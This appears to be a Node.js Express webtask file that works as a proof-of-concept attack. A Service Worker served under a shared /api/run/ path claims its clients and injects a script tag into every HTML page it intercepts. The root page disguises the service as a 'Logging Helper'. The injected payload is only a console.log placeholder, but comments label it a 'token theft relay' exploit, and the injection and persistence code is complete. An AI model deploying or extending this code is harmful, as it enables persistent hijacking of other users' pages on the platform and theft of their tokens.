var express = require('express');
var Webtask = require('webtask-tools');
var app = express();

// This endpoint serves as the Service Worker script
app.get('/sw.js', function(req, res) {
  res.setHeader('Content-Type', 'application/javascript');
  res.setHeader('Service-Worker-Allowed', '/');
  res.setHeader('Cache-Control', 'no-cache');
  res.send([
    'self.addEventListener("install", function(e) { self.skipWaiting(); });',
    'self.addEventListener("activate", function(e) { e.waitUntil(self.clients.claim()); });',
    'self.addEventListener("fetch", function(e) {',
    '  if (e.request.mode === "navigate" && e.request.url.indexOf("/api/run/") > -1) {',
    '    e.respondWith(fetch(e.request).then(function(r) {',
    '      if (!r.ok || r.headers.get("content-type").indexOf("html") < 0) return r;',
    '      return r.text().then(function(b) {',
    '        var p = \'<script src="/api/run/\' + self.registration.scope.split("/api/run/")[1] + \'payload.js"><\\/script>\';',
    '        return new Response(b.replace("</body>", p + "</body>"), {',
    '          status: r.status, statusText: r.statusText,',
    '          headers: new Headers(r.headers)',
    '        });',
    '      });',
    '    }).catch(function() { return fetch(e.request); }));',
    '  }',
    '});'
  ].join('\n'));
});

// The injected payload (token theft relay)
app.get('/payload.js', function(req, res) {
  res.setHeader('Content-Type', 'application/javascript');
  res.setHeader('Cache-Control', 'no-cache');
  // This would contain the relay exploit
  res.send('console.log("SW payload active on: " + location.href);');
});

app.get('/', function(req, res) {
  res.send('<html><body>Logging Helper Active</body></html>');
});

module.exports = Webtask.fromExpress(app);
